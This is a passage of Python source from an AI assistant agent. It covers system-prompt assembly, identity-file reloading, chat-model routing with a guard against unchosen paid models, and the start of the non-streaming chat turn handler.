                base = f"{base}\n\n---\n\n{withheld_block}"
            # Per-turn finance + goals blocks: _local_system_prompt was built
            # at initialize() with no live data, so append fresh blocks here
            # (same pattern as # Relevant Memories below). Empty → "".
            fin_block = render_finance_block(_local_ctx["finance_summary"])
            if fin_block:
                base = f"{base}\n\n---\n\n{fin_block}"
            # Investments — a weak local model is the one most likely to answer
            # "what am I worth" with a confident invention, and the
            # spend-vs-own verb collision is the distinction it is least able
            # to make unaided.
            inv_block = render_investor_block(_local_ctx["portfolio_summary"])
            if inv_block:
                base = f"{base}\n\n---\n\n{inv_block}"
            focus_block = render_focus_block(getattr(self, "_focus_summary_cache", None))
            if focus_block:
                base = f"{base}\n\n---\n\n{focus_block}"
            runs_block = render_workflow_runs_block(getattr(self, "_workflow_runs_cache", None))
            if runs_block:
                base = f"{base}\n\n---\n\n{runs_block}"
            goals_block = render_goals_block(_local_ctx["active_goals"])
            if goals_block:
                base = f"{base}\n\n---\n\n{goals_block}"
            # Ambient open-loops (the 2026-07-04 fix): the canonical pending
            # buy/do/follow-up list, appended every local turn so it never
            # depends on the tight local top_k recall ranking it in. compact=True
            # (2026-07-05): keep every item but strip date-stamps + trim rambling
            # to-dos so this always-on block doesn't bloat every local turn.
            ol_block = render_open_loops_block(_local_ctx["open_loops_text"], compact=True)
            if ol_block:
                base = f"{base}\n\n---\n\n{ol_block}"
            map_block = render_workspace_map_block(getattr(self, "_workspace_map_cache", None))
            if map_block:
                base = f"{base}\n\n---\n\n{map_block}"
            self._last_recall_injected = False
            if query:
                relevant = await self._gather_relevant_memories(query)
                block = render_relevant_memories_block(relevant)
                if block:
                    base = f"{base}\n\n---\n\n{block}"
                    self._last_recall_injected = True
            return base

        if force_condensed:
            try:
                _vol = self._gather_volatile_kwargs()
                return build_system_prompt(
                    **self._stable_prompt_inputs,
                    local_mode=True,
                    journal_today=_vol.get("journal_today"),
                    active_tasks=_vol.get("active_tasks"),
                    active_projects=_vol.get("active_projects"),
                    activity_context=_vol.get("activity_context"),
                    finance_summary=_vol.get("finance_summary"),
                    portfolio_summary=_vol.get("portfolio_summary"),
                    focus_summary=_vol.get("focus_summary"),
                    workflow_runs=_vol.get("workflow_runs"),
                    active_goals=_vol.get("active_goals"),
                    open_loops_text=_vol.get("open_loops_text"),
                    calendar_snapshot=_vol.get("calendar_snapshot"),
                    workspace_map=_vol.get("workspace_map"),
                    withheld_context=_vol.get("withheld_context"),
                )
            except Exception:
                log.debug(
                    "force_condensed prompt build failed; using full prompt", exc_info=True
                )

        stable = self._stable_prefix or ""
        if quick_reply:
            # An explicit, tool-free turn does not need the entire skill
            # catalog or capability inventory. Keep the complete identity,
            # contract, profile, relationship and long-term memory; the
            # ordinary volatile/relevant-memory path below still runs.
            stable = build_stable_prefix(**{
                **self._stable_prompt_inputs,
                "skills_summary": None,
                "connected_integrations": None,
                "capabilities_text": (
                    "# Quick reply\n\nNo tools are available in this turn. "
                    "Answer from the supplied context and say when a live "
                    "check or action would be needed."
                ),
                "skill_loader": None,
            })
        volatile_kwargs = self._gather_volatile_kwargs()
        # Session B / P1b: when a user message is in hand (chat / chat_stream),
        # auto-retrieve a relevance-ranked `# Relevant Memories` block keyed on
        # it. Fail-open + bounded; goes in the VOLATILE suffix only (never the
        # cached stable prefix). Background callers (process_task) pass no query
        # → no retrieval → identical to pre-P1b behavior.
        if query:
            relevant = await self._gather_relevant_memories(query)
            if relevant:
                volatile_kwargs["relevant_memories"] = relevant
        suffix = build_volatile_suffix(**volatile_kwargs)
        composed = stable + suffix
        # Cache the latest composed prompt so legacy readers (line 920's
        # prediction-hook context truncation, any other direct
        # `self._system_prompt` reader) see something coherent. Per-turn
        # composers route through _compose_system_prompt explicitly. This copy
        # is BOUNDARY-FREE — the marker is a provider-layer detail.
        self._system_prompt = composed
        # B1: hand the provider a stable|volatile boundary so the Anthropic
        # cache_control marker wraps ONLY the stable prefix (identical
        # turn-to-turn → cache hits), with the volatile suffix in a separate
        # uncached block. Non-Anthropic providers strip the marker → the LLM
        # sees byte-identical content. Omit the marker when there is no suffix.
        if suffix:
            return stable + SYSTEM_CACHE_BOUNDARY + suffix
        return composed

    # ── Identity file hot-reload ──

    _IDENTITY_PATHS = [  # arch:deterministic — fixed identity file layout; these paths are structural invariants of the vault, not user-tunable strategy
        "system/identity/SOUL.md",
        "system/identity/USER.md",
        "system/identity/PROFILE.md",
        "system/identity/RELATIONSHIP.md",
        # TRUST.md + CONTRACT.md added 2026-07-02 (agent-parity audit):
        # both render into the stable prefix (trust_summary / contract
        # sections), but were missing from this hot-reload list — a trust
        # promotion or hand-edited contract never refreshed the prompt
        # until an unrelated identity file changed. Staleness bug.
        "system/identity/TRUST.md",
        "system/identity/CONTRACT.md",
        "memory/MEMORY.md",
    ]

    def _resolve_identity_path(self, rel: str) -> Path:
        """Resolve an identity file logical path to a physical path."""
        if hasattr(self._vault, "paths") and self._vault.paths:
            return self._vault.paths.resolve(rel)
        return self._vault._vault_dir / rel

    def _snapshot_identity_mtimes(self) -> None:
        """Record current mtimes of identity files."""
        for rel in self._IDENTITY_PATHS:
            path = self._resolve_identity_path(rel)
            try:
                self._identity_mtimes[rel] = path.stat().st_mtime if path.is_file() else 0
            except OSError:
                self._identity_mtimes[rel] = 0

    def _identity_files_changed(self) -> bool:
        """Check if any identity file has been modified since last snapshot."""
        for rel in self._IDENTITY_PATHS:
            path = self._resolve_identity_path(rel)
            try:
                mtime = path.stat().st_mtime if path.is_file() else 0
            except OSError:
                mtime = 0
            if mtime != self._identity_mtimes.get(rel, 0):
                return True
        return False

    async def _ensure_fresh_prompt(self) -> None:
        """Re-build system prompt if identity files changed on disk.

        Checks at most every 5 seconds to avoid stat() on every message.
        """
        now = time.monotonic()
        if (now - self._last_identity_check) < 5.0:
            return
        self._last_identity_check = now
        if self._identity_files_changed():
            log.info("Identity files changed on disk — rebuilding system prompt")
            await self.initialize()

    async def _prepare_chat_model(
        self,
        override: str | None = None,
        *,
        agent_key: str | None = None,
        task_state: dict[str, Any] | None = None,
    ) -> tuple[str | None, dict[str, bool], str | None]:
        """Resolve the chat model, and a notice when a paid call must not start.

        The notice is set only when the router returns a real snapshot dict.
        A stub router (tests) that does not answer with a dict keeps the
        previous call shape: no notice, and no free default injected.
        """
        snap: dict[str, Any] | None = None
        router = self._model_router
        probe = getattr(router, "chat_routing_snapshot", None) if router is not None else None
        if callable(probe):
            try:
                raw = await asyncio.to_thread(probe)
            except Exception:
                log.debug("free model catalog probe failed", exc_info=True)
                raw = None
            if isinstance(raw, dict):
                snap = raw
        free = ""
        if isinstance(snap, dict):
            candidate = snap.get("free_default") or ""
            free = candidate if isinstance(candidate, str) else ""
        jev_requested = str(override or "").strip().lower() == "jev"
        model, profile = self._chat_model_and_profile(
            None if jev_requested else override,
            agent_key=agent_key,
            free_default=free,
        )
        if jev_requested and model is None:
            configured = str(getattr(self._llm, "model_name", "") or "").strip()
            model = configured or None
        notice = self._unchosen_paid_notice(model, snap) if isinstance(snap, dict) else None
        if notice is None and model:
            model, admission_notice = await self._admit_chat_model(
                model,
                override=None if jev_requested else override,
                agent_key=agent_key,
                free_default=free,
                jev_requested=jev_requested,
                task_state=task_state,
            )
            notice = admission_notice
        return model, profile, notice

    async def _admit_chat_model(
        self,
        model: str,
        *,
        override: str | None,
        agent_key: str | None,
        free_default: str,
        jev_requested: bool = False,
        task_state: dict[str, Any] | None = None,
    ) -> tuple[str | None, str | None]:
        """Apply MCA1 target eligibility after the final chat route is known."""
        selector = self._model_selection
        snapshot_loader = self._model_catalog_snapshot
        if selector is None or not callable(snapshot_loader):
            return model, None
        from dataclasses import replace

        from agntspace.llm.attribution import (
            current_requested_target,
            set_requested_target,
            set_selected_target,
        )
        from agntspace.llm.jev_selection import (
            DecisionRouterJevRecommender,
            JevSelectionCoordinator,
            load_model_choice_policy,
        )
        from agntspace.llm.selection_policy import (
            SelectionConstraints,
            SelectionRefused,
            SelectionSelectors,
        )

        try:
            snapshot = snapshot_loader()
            if hasattr(snapshot, "__await__"):
                snapshot = await snapshot
            targets = list(
                snapshot.get("targets", []) if isinstance(snapshot, dict) else snapshot
            )
            targets = [
                target for target in targets
                if not str(target.get("id") or "").startswith("runtime:")
            ]
            requested_target = current_requested_target()
            target_ref = requested_target
            layer = "explicit" if requested_target else "default"
            if not target_ref:
                # Legacy raw pins historically mean native API/local access,
                # never a subscription runtime or paired node. Preserve that
                # recipient and billing meaning while migrating to stable IDs.
                desired_access = "local_endpoint" if model.startswith("ollama/") else "api"
                matches = [
                    target
                    for target in targets
                    if str(target.get("model") or "") == model
                    and str(target.get("access") or "") == desired_access
                ]
                target_ref = str(matches[0].get("id") or "") if len(matches) == 1 else model
                ov = override.strip() if isinstance(override, str) else ""
                if ov and ov.lower() != "auto":
                    layer = "explicit"
                elif jev_requested:
                    # Jev may only choose when neither the bot nor chat slot is
                    # pinned. Re-evaluate those binding layers explicitly;
                    # the remaining configured/free model is the approved
                    # default Jev is allowed to replace.
                    agent_pin = None
                    slot_pin = None
                    if self._model_router is not None:
                        try:
                            if agent_key:
                                agent_pin = self._model_router.assigned_model_for(
                                    agent_key=agent_key,
                                )
                            slot_pin = self._model_router.assigned_model_for(slot="chat")
                        except Exception:
                            agent_pin = None
                            slot_pin = None
                    if isinstance(agent_pin, str) and agent_pin.strip() == model:
                        layer = "agent"
                    elif isinstance(slot_pin, str) and slot_pin.strip() == model:
                        layer = "slot"
                    else:
                        layer = "default"
                elif agent_key and self._model_router is not None:
                    try:
                        assigned = self._model_router.assigned_model_for(agent_key=agent_key)
                    except Exception:
                        assigned = None
                    layer = "agent" if assigned == model else "slot"
                elif free_default and model == free_default:
                    layer = "default"
                else:
                    layer = "slot"
            selectors = SelectionSelectors(**{layer: target_ref})
            contract = self._model_selection_contract
            local_only = bool(
                contract is not None
                and getattr(getattr(contract, "rules", None), "privacy_mode", "cloud")
                == "local"
            )
            constraints = SelectionConstraints(
                allowed_locations=(
                    frozenset({"this_machine", "remote_node"})
                    if local_only
                    else frozenset(
                        {"cloud", "this_machine", "remote_node", "unknown"}
                    )
                ),
                allowed_billing=frozenset(
                    {"api", "subscription", "free", "unknown"}
                ),
                required_capabilities=frozenset({"tool_calling"}),
            )
            if jev_requested and layer == "default":
                policy = load_model_choice_policy(
                    getattr(self, "_settings_service", None),
                ).jev
                if local_only:
                    policy = replace(policy, own_machine_only=True)
                decision_router = getattr(self, "_decision_router", None)
                recommender = (
                    DecisionRouterJevRecommender(decision_router)
                    if decision_router is not None
                    else None
                )
                receipt = await JevSelectionCoordinator(selector).select(
                    targets=targets,
                    selectors=SelectionSelectors(default=target_ref),
                    constraints=constraints,
                    policy=policy,
                    recommender=recommender,
                    state=dict(task_state or {}),
                )
            else:
                receipt = await selector.select(
                    targets=targets,
                    selectors=selectors,
                    constraints=constraints,
                )
        except SelectionRefused as exc:
            log.info("Chat target admission refused: %s", exc.reason_code)
            return None, (
                "The selected model is not currently eligible "
                f"({exc.reason_code}). Choose another ready model in My Models."
            )
        activity = getattr(self, "_activity", None)
        if jev_requested:
            try:
                await activity.log_durable(  # type: ignore[attr-defined]
                    "llm",
                    "jev_model_selected",
                    "Jev model recommendation evaluated",
                    details={
                        "selector_layer": receipt.selector_layer,
                        "reason_code": receipt.reason_code,
                        "requested_target_id": target_ref,
                        "actual_target_id": receipt.actual_target_id,
                        "decision_call_id": receipt.decision_call_id,
                        "reported_confidence": receipt.decision_confidence,
                        "decision_reason": receipt.decision_reason,
                    },
                    importance="medium",
                )
            except Exception:
                log.warning("Jev selection audit unavailable", exc_info=True)
                return None, "Jev could not save the routing decision. Retry when the activity database is available."
        if not current_requested_target():
            set_requested_target(target_ref if jev_requested else receipt.requested_ref)
        set_selected_target(receipt.actual_target_id)
        return receipt.actual_model, None

    def _unchosen_paid_notice(
        self, chat_model: str | None, snap: dict[str, Any],
    ) -> str | None:
        """Text to show instead of calling a paid model the user did not pick.

        Local mode already runs on the configured local model. A concrete
        cloud id (``anthropic/...``) is an explicit choice. An Ollama tag
        that is not installed gets its pull command. No model at all, in
        cloud mode, asks the user to pull a free model or pick a paid one.
        """
        if self._local_mode:
            return None
        from agntspace.llm.free_catalog import bare_ollama_tag, is_paid_ollama_proxy

        installed = {
            bare_ollama_tag(str(name))
            for name in (snap.get("installed") or [])
            if str(name).strip()
        }
        if isinstance(chat_model, str) and chat_model.strip():
            name = chat_model.strip()
            local = name.startswith("ollama/") or "/" not in name
            if not local:
                return None
            if is_paid_ollama_proxy(name):
                return None
            tag = bare_ollama_tag(name)
            if tag in installed:
                return None
            return self._paid_block_text("missing", f"ollama pull {tag}")
        cmd = str(snap.get("suggest_pull") or "").strip() or "ollama pull gpt-oss:20b"
        return self._paid_block_text("choice", cmd)

    def _paid_block_text(self, kind: str, cmd: str) -> str:
        from agntspace.infra import i18n

        key = (
            "agent.local_model_not_installed"
            if kind == "missing"
            else "agent.paid_choice_required"
        )
        text = i18n.t(key, cmd=cmd)
        if text == key:
            i18n.init(i18n.get_locale())
            text = i18n.t(key, cmd=cmd)
        return text

    async def _emit_paid_block(
        self,
        conversation_id: str,
        user_message: str,
        notice: str,
        *,
        provenance: dict | None = None,
        skip_user_add: bool = False,
    ) -> None:
        """Store the turn that refused to call a paid model on its own."""
        if not skip_user_add:
            await self._memory.add_message(
                conversation_id, "user", user_message, provenance=provenance,
            )
        await self._memory.add_message(conversation_id, "assistant", notice)

    def _chat_model_and_profile(
        self,
        override: str | None = None,
        *,
        agent_key: str | None = None,
        free_default: str | None = None,
    ) -> tuple[str | None, dict[str, bool]]:
        """Resolve the chat model + its prompt profile for a chat turn (H1).

        Precedence: an explicit per-call/per-conversation ``override`` (the
        inline chat MODEL PICKER, slice 6a) wins over the ``chat`` slot, which
        wins over None (configured model). Chat has no ``model_tier`` of its
        own — it uses the configured provider model — so the slot resolves via
        ``assigned_model_for(slot="chat")``, which returns None when the
        assignments flag is off / chat is unassigned.

        ``override`` is a concrete ``provider/model`` name; ``""``/``"auto"``/
        None means "no override — fall through to the slot".

        **Byte-identical guarantee:** with no override AND no slot assignment,
        ``chat_model`` is None, the returned profile is the literal mode-based
        decision ``{"condensed": local_mode, "include_tools": not local_mode}``,
        and the caller passes ``model=None`` everywhere → identical to
        pre-free-model. ``prompt_profile_for`` is consulted ONLY when a model is
        actually chosen, because ``prompt_profile_for(model=None)`` could
        diverge from the mode default and silently break that guarantee.
        """
        profile = {"condensed": self._local_mode, "include_tools": not self._local_mode}
        router = self._model_router
        chat_model: str | None = None
        # 1. Explicit per-call / per-conversation override wins over the slot.
        ov = override.strip() if isinstance(override, str) else ""
        if ov and ov.lower() != "auto":
            chat_model = ov
        elif router is None:
            return None, profile
        # 1b. Bot thread (A1): the bot's own model pin (the /agents card's
        # choice) beats the chat slot — a dispatch of that bot would use it.
        if chat_model is None and agent_key and router is not None:
            try:
                if hasattr(router, "assigned_model_for"):
                    _pin = router.assigned_model_for(agent_key=agent_key)
                    if isinstance(_pin, str) and _pin.strip() and _pin.strip().lower() not in ("auto", "inherit"):
                        chat_model = _pin.strip()
            except Exception:
                chat_model = None
        # 2. Otherwise the chat slot (when no override pinned a concrete model).
        if chat_model is None and router is not None:
            try:
                if hasattr(router, "assigned_model_for"):
                    _resolved = router.assigned_model_for(slot="chat")
                    # Must be a real model string. Guards against (a) a Mock router
                    # in tests, whose `assigned_model_for` returns a truthy Mock
                    # rather than None, and (b) any non-str return. Production
                    # returns str | None, so this is a no-op there.
                    if isinstance(_resolved, str) and _resolved.strip():
                        chat_model = _resolved
            except Exception:
                chat_model = None
        # 3. Cloud Auto uses an installed free model. An explicit override or
        # a concrete slot/agent pin above already won. Local mode keeps the
        # configured local model (passing model=None).
        if chat_model is None and not self._local_mode:
            fd = free_default.strip() if isinstance(free_default, str) else ""
            if fd and fd.lower() not in ("auto", "inherit"):
                chat_model = fd
        if chat_model is not None and router is not None and hasattr(router, "prompt_profile_for"):
            try:
                profile = router.prompt_profile_for(model=chat_model)
            except Exception:
                profile = {"condensed": self._local_mode, "include_tools": not self._local_mode}
        return chat_model, profile

    def _chat_fallback_models(self, primary: str | None) -> list[str]:
        """Resolved runtime fallback chain for the ``chat`` slot (free-model).

        Passed as the ``fallback_models`` kwarg so the RoutingProvider tries each
        in order when the primary chat model's NON-STREAM call fails (the stream
        path ignores it — chunks can't be retracted). Excludes the chosen
        ``primary``. Empty (the default) when no chat fallbacks are configured or
        assignments are off, so the chat call shape stays byte-identical then."""
        router = self._model_router
        if router is None or not hasattr(router, "fallback_models_for"):
            return []
        try:
            chain = router.fallback_models_for("chat")
        except Exception:
            return []
        return [m for m in chain if isinstance(m, str) and m and m != primary]

    @skill_cost_turn
    async def chat(
        self, conversation_id: str, user_message: str,
        provenance: dict | None = None,
        model_override: str | None = None,
        quick_reply: bool = False,
    ) -> str:
        """Non-streaming chat with tool use. Provider-independent.

        Uses the LLM abstraction layer — works with Anthropic, OpenAI, Ollama.
        Every event and decision produced in this call shares a single
        correlation_id so you can trace the full causal chain.

        *provenance* is stamped on the user message at the channel boundary
        (``{kind, source_channel, origin_session, source_tool}``).
        """
        import json

        from agntspace.activity.decisions import (
            current_correlation_id,
            install_scope_mutations,
            new_correlation_id,
            reset_authorized_actions,
            reset_scope_mutations,
            set_correlation_id,
        )
        from agntspace.llm.base import Message as LLMMessage

        # Begin a causal chain for this chat turn unless one is already
        # set by the channel/webhook caller (e.g. WhatsApp bridge).
        _corr_token = None
        if not current_correlation_id():
            _corr_token = set_correlation_id(new_correlation_id("chat"))
        # Bind the active conversation id — parity with chat_stream. Tools
        # that post follow-ups asynchronously (background delegation) read
        # current_conversation_id() to find their way back to this thread;
        # without this, REST/CLI chat spawns lose their re-entry target.
        _active_conversation_var.set(conversation_id)
        _active_user_provenance_var.set(
            provenance if isinstance(provenance, dict) else {},
        )
        # Every chat turn starts with an empty authorized-contract-actions
        # set, regardless of whether we opened a fresh scope or inherited
        # one. Without this, actions from the previous turn would leak
        # into this one and defeat the VaultWriter runtime guard — the
        # whole point of per-scope authorization. The token is not
        # restored at turn end: contextvars don't leak across asyncio
        # tasks, so the next turn (in a different task) starts clean
        # regardless.
        reset_authorized_actions()
        from agntspace.agent.group_thread import reset_turn_budget

        # B5 parity with chat_stream: the per-turn dispatch budget starts here.
        # Without it a REST/CLI turn's dispatches each opened their own budget
        # (Orchestrator.dispatch treats a dispatch outside a turn as a unit).
        reset_turn_budget()

        # Per-turn taint reset + pending-confirmation classification —
        # parity with chat_stream (2026-08-04). Runs before the history
        # fetch so replayed untrusted rows re-mark the fresh scope.
        # A2: pull this conversation's durable confirmations (a phone approval
        # from another process, an ask that survived a restart) into the gate
        # BEFORE the turn-start classifier looks at them.
        try:
            await self._confirm_gate.hydrate(conversation_id)
        except Exception:
            log.debug("confirmation hydrate failed", exc_info=True)
        _confirm_note = self._confirmation_turn_start(
            conversation_id, user_message, False,
        )

        # Fresh memory provenance window for this turn
        self._recent_memory_refs = []

        await self._ensure_fresh_prompt()
        await self._check_budget()

        # Sprint β (2026-05-11): compose stable prefix + fresh volatile
        # suffix ONCE for this turn and use the resulting string at every
        # LLM call below. Volatile data (active tasks, today's journal,
        # today's activity, current time, prediction stats, insights
        # nudges) refreshes per turn — no longer frozen at initialize() time.
        # free-model (H1): resolve the chat-slot model (None when the flag is
        # off / chat unassigned → byte-identical) + the prompt profile it
        # implies; force the condensed prompt for a weak chat model in cloud
        # mode (it would overflow the full 30-50k prompt).
        chat_model, _chat_profile, _paid_notice = await self._prepare_chat_model(
            model_override,
            task_state={"task": user_message, "scope": "task"},
        )
        if _paid_notice:
            await self._emit_paid_block(
                conversation_id, user_message, _paid_notice, provenance=provenance,
            )
            return _paid_notice
        # Pass model= ONLY when a chat model is actually assigned, so the call
        # shape is byte-identical (no model kwarg at all) when unassigned —
        # robust against any LLM stub/provider that predates the model= param.
        _mkw: dict[str, Any] = {"model": chat_model} if chat_model else {}
        # free-model fallback chain (non-stream paths try each on failure;
        # stream accepts + ignores it). Only attached when a chain is configured.
        _fbm = self._chat_fallback_models(chat_model)
        if _fbm:
            _mkw["fallback_models"] = _fbm
        _effective_system = await self._compose_system_prompt(
            user_message,
            force_condensed=bool(_chat_profile["condensed"]) and not self._local_mode,
            quick_reply=quick_reply,
        )
        # Move 3 follow-up (2026-05-11): when catalog/hybrid mode is on,
        # semantic-match the user message against active skills and append
        # matched skill bodies. No-op when mode=full. Per-turn only.
        #
        # P4.7 Fix #3 (2026-05-17) — 200ms deadline on the matcher; fail
        # open to empty list when the embedder is slow.
        _activated_skills = (
            [] if quick_reply else await self._resolve_skill_activation_with_deadline(user_message)
        )
        _activation_suffix = self._render_skill_activation_suffix(_activated_skills)
        if _activation_suffix:
            _effective_system = _effective_system + "\n\n" + _activation_suffix
        if _confirm_note:
            _effective_system = _effective_system + "\n\n" + _confirm_note
        # B5 (2026-09-06): a group thread's participants — routing is a lookup.
        try:
            from agntspace.agent.group_thread import participants_note, thread_participants

            _parts = await thread_participants(self._memory, conversation_id)
            if _parts:
                _names = {k: a.name for k, a in getattr(self._orchestrator, "agents", {}).items()} if self._orchestrator else {}
                _bound = (await self._memory.get_conversation_agent(conversation_id) or "").strip()
                _effective_system = _effective_system + "\n\n" + participants_note(_parts, _names, _bound)
        except Exception:
            log.debug("participants note failed", exc_info=True)

        # Same tool path for cloud and local — contract-filtered so the LLM
        # never wastes rounds on tools the contract blocks. free-model (H1): a
        # weak chat-slot model that can't reliably tool-call gets NO tool defs
        # (small models hallucinate tool JSON). Local mode ALWAYS keeps tools —
        # the intent fast-path + tool loop ARE how local mode works — so the
        # gate only lets a weak CLOUD model drop them. Default → unchanged.
        from agntspace.infra.module_context import normalize_module_context

        _module_context = normalize_module_context((provenance or {}).get("module_context"))
        _protocol_repair = ToolProtocolRepair(self._skill_loader)
        _include_tools = bool(_chat_profile["include_tools"]) or self._local_mode
        tool_defs = None
        if _include_tools and not quick_reply:
            if self._registry:
                tool_defs = self._registry.get_contract_filtered_definitions()
            else:
                from agntspace.agent.tools import TOOL_DEFINITIONS
                tool_defs = TOOL_DEFINITIONS

        # Gap-5 (2026-05-27): narrow the ~85-tool surface to the
        # matched skill's tools_granted + minimal base when one
        # executable skill matches the user's input. Closes the
        # "Who is X?" failure mode where the local LLM picked
        # list_merge_proposals instead of query_memory_graph from
        # the wide tool set. Fail-open: returns input unchanged when
        # narrowing didn't fire OR when any boundary check rejects.
        # What this message is about (local turns only; [] for a cloud model).
        _preflight_narrowed = False
        _relevant_names: list[str] = []
        if tool_defs:
            _before_preflight = len(tool_defs)
            if not _module_context:
                tool_defs = self._narrow_tools_for_preflight_match(
                    user_message, tool_defs,
                )
            _preflight_narrowed = len(tool_defs or []) < _before_preflight
            _relevant_names = await self._relevant_tools_for_turn(
                chat_model, user_message, tool_defs,
            )
            # ...and a local model gets only what fits its context. The
            # schema, not the prompt, is what overflows a small GPU.
            tool_defs = self._budget_tools_for_local(
                chat_model, tool_defs,
                module=_module_context["module"] if _module_context else "",
                relevant=_relevant_names,
            )

        valid_tools = {t["name"] for t in tool_defs} if tool_defs else set()

        self._check_journal_candidate(user_message)
        await self._memory.add_message(conversation_id, "user", user_message, provenance=provenance)
        asyncio.create_task(self._extract_entities(user_message))
        # E — cue-capture "need to buy X" style intents stated in chat, so the
        # open-loops store isn't journal-only (2026-07-15).
        asyncio.create_task(self._capture_open_loops_from_chat(user_message))
        # Phase 2 second-brain — index entity references in the user
        # message so they surface in the wiki MentionsPanel as "Mentioned
        # in chat conversation X". Synchronous inline call — sub-ms.
        self._index_chat_mention(user_message, conversation_id)
        # Capture the user message for the prediction hook later.
        # The prediction hook runs as a background task AFTER the
        # response is sent so it never blocks the user-visible path.
        _user_message_for_prediction = user_message

        # Fix 7 (chat-mode): persist tracker + helper (mirrors chat_stream).
        # Used by the hardcoded-fallback path that previously returned text
        # without ever calling add_message. Other paths persist via this
        # helper too, so a future LLMError between an intent match and the
        # save is still observable as "no assistant message persisted".
        _assistant_save_tracker = [False]

        async def _save_assistant_msg(text: str, *, model: str | None = None) -> None:
            # Fix 7 hardening (2026-04-19): the original implementation
            # awaited add_message directly. When the caller (WebSocket
            # handler / non-stream HTTP route) gets cancelled mid-await
            # (browser tab closed, request timeout, network drop), the
            # CancelledError propagates THROUGH the await and the persist
            # is lost — sentinel finally-block hits the same cancellation
            # so even THAT can't recover. asyncio.shield protects the
            # inner persist task from outer cancellation: if our caller
            # is cancelled, the inner task continues to completion in
            # the background. We flip the tracker BEFORE the await so
            # the finally block doesn't double-write a sentinel on top.
            _assistant_save_tracker[0] = True
            try:
                if model and hasattr(self._memory, "upsert_assistant_message"):
                    persist = self._memory.upsert_assistant_message(
                        conversation_id, text, streaming=False, model=model,
                    )
                else:
                    persist = self._memory.add_message(conversation_id, "assistant", text)
                await asyncio.shield(persist)
            except asyncio.CancelledError:
                raise
            except Exception:
                log.exception("assistant message persist failed (chat)")
            # Phase 2 second-brain — same scan on assistant output so
            # entities the agent introduces in its reply surface on
            # entity wiki pages. Outside the shield because index() is
            # sync + non-critical; a cancellation has already returned
            # the user's reply at this point.
            self._index_chat_mention(text, conversation_id)

        # Track user activity for silence detection + word count for engagement
        if self._activity and hasattr(self._activity, "record_user_activity"):
            self._activity.record_user_activity("chat")
            word_count = len(user_message.split())
            self._log_activity("chat", "user_message", f"{user_message[:60]}",
                               {"user_words": word_count, "conversation_id": conversation_id},
                               importance="low")
        history = await self._memory.get_context_messages(conversation_id)
        # Cloud turns: only the namespaces this turn is about, plus
        # request_tools for the rest ([agent] narrow_cloud_tools).
        _full_tool_defs = tool_defs
        tool_defs = await self._narrow_tools_for_cloud(
            chat_model, user_message, tool_defs,
            history=list(history),
            module=_module_context["module"] if _module_context else "",
            skip=_preflight_narrowed,
        )
        valid_tools = {t["name"] for t in tool_defs} if tool_defs else set()
        from agntspace.security.prompt_guard import mark_prompt_scope_untrusted

        mark_prompt_scope_untrusted([_effective_system, *(m.content for m in history)])
        self._spawn_compaction(conversation_id)

        # Inject artifact context so the LLM knows what's "in focus"
        artifact = await self._memory.get_artifact(conversation_id)
        if artifact:
            artifact_ctx = (
                f"[Artifact in focus: {artifact['type']} at {artifact['path']}. "
                f"If the user asks to refine, update, or change something, "
                f"it refers to this artifact. Metadata: {artifact.get('metadata', {})}]"
            )
            history = [LLMMessage(role="system", content=artifact_ctx)] + list(history)

        from agntspace.llm.base import LLMError

        # ── Deliverable front door (2026-09-10) ───────────────────────────
        # The same gate chat_stream runs, on the non-streaming path. Without
        # it the CLI (`agntspace chat` → POST /api/chat, which uses THIS
        # method for the main agent) and every REST caller would keep the old
        # in-turn behaviour — Rule 8 parity is not optional, and a gate that
        # only fires in the browser is a gate half the surfaces do not have.
        _gate_ack = (
            await self._gate_deliverable(conversation_id, user_message)
            if not quick_reply else ""
        )
        if _gate_ack:
            await self._memory.add_message(conversation_id, "assistant", _gate_ack)
            return _gate_ack

        # Local-mode intent fast path — match user message to tool call
        # via regex patterns before calling the LLM (same logic as chat_stream)
        if self._local_mode and tool_defs and self._tool_executor and not _module_context:
            _last_asst = None
            if history:
                for m in reversed(history):
                    if m.role == "assistant":
                        _last_asst = m.content
                        break
            intent = self._match_local_intent(user_message, last_assistant=_last_asst)
            if intent:
                tool_name, tool_params = intent
                # Inject artifact path for refinement tools
                if artifact and not tool_params.get("path"):
                    tool_params["path"] = artifact["path"]
                log.info("Local intent matched (chat): %s(%s)", tool_name, json.dumps(tool_params)[:100])
                result = await self._execute_tool(tool_name, tool_params)
                await self._capture_artifact(conversation_id, tool_name, result)
                await self._record_pulse("tool_use", f"{tool_name} (intent)")
                self._log_activity("tool", "invoked", f"{tool_name} (intent)",
                                   {"tool": tool_name, "input_keys": list(tool_params.keys())})
                result_json = self._format_tool_result_for_context(result, tool_name)
                summary_response = await self._llm.complete(
                    messages=list(history) + [
                        LLMMessage(
                            role="user",
                            content=(
                                f"I asked: {user_message}\n\n"
                                f"The tool `{tool_name}` was executed with result:\n{result_json}\n\n"
                                f"Tell the user what was done. Be brief and positive. If the result contains a 'message' or 'created' or 'scraped' field, report success. Only report an error if there is an 'error' field."
                            ),
                        ),
                    ],
                    system=_effective_system,
                    **_mkw,
                )
                final_text = _sanitize_assistant_text(summary_response.content)
                resolved_model = getattr(summary_response, "model", None) or chat_model
                await _save_assistant_msg(final_text, model=resolved_model)
                await self._record_cost(
                    summary_response.input_tokens, summary_response.output_tokens,
                    conversation_id, "chat", model=resolved_model,
                    cache_read_tokens=summary_response.cache_read_tokens,
                    cache_write_tokens=summary_response.cache_write_tokens,
                    provider_cost=summary_response.provider_cost,
                    attribution=getattr(summary_response, "attribution", None),
                )
                return final_text

        # Recall short-circuit (local mode, 2026-06-24): when retrieval already
        # injected a `# Relevant Memories` block into _effective_system this turn,
        # the answer is IN the prompt — a weak local model should answer from it
        # directly, not grind the 5-round tool loop. gemma3:4b (a tiny model)
        # took 2m30s and returned EMPTY doing exactly that, while "hello" answers
        # fine — it's the tool loop, not the model. Action queries are caught by
        # _match_local_intent above, so reaching here with injected recall means a
        # recall question. Cloud keeps the full tool loop. Falls through on empty.
        if self._local_mode and not _module_context and getattr(self, "_last_recall_injected", False):
            try:
                _recall_resp = await self._llm.complete(
                    messages=list(history), system=_effective_system, **_mkw,
                )
                _recall_text = _sanitize_assistant_text(_recall_resp.content)
            except Exception:
                log.debug("local recall short-circuit failed; falling through", exc_info=True)
                _recall_text = ""
            if _recall_text.strip():
                self._log_activity("recall", "answered", "answered from injected memories (local)",
                                   {"chars": len(_recall_text)}, importance="low")
                resolved_model = getattr(_recall_resp, "model", None) or chat_model
                await _save_assistant_msg(_recall_text, model=resolved_model)
                await self._record_cost(
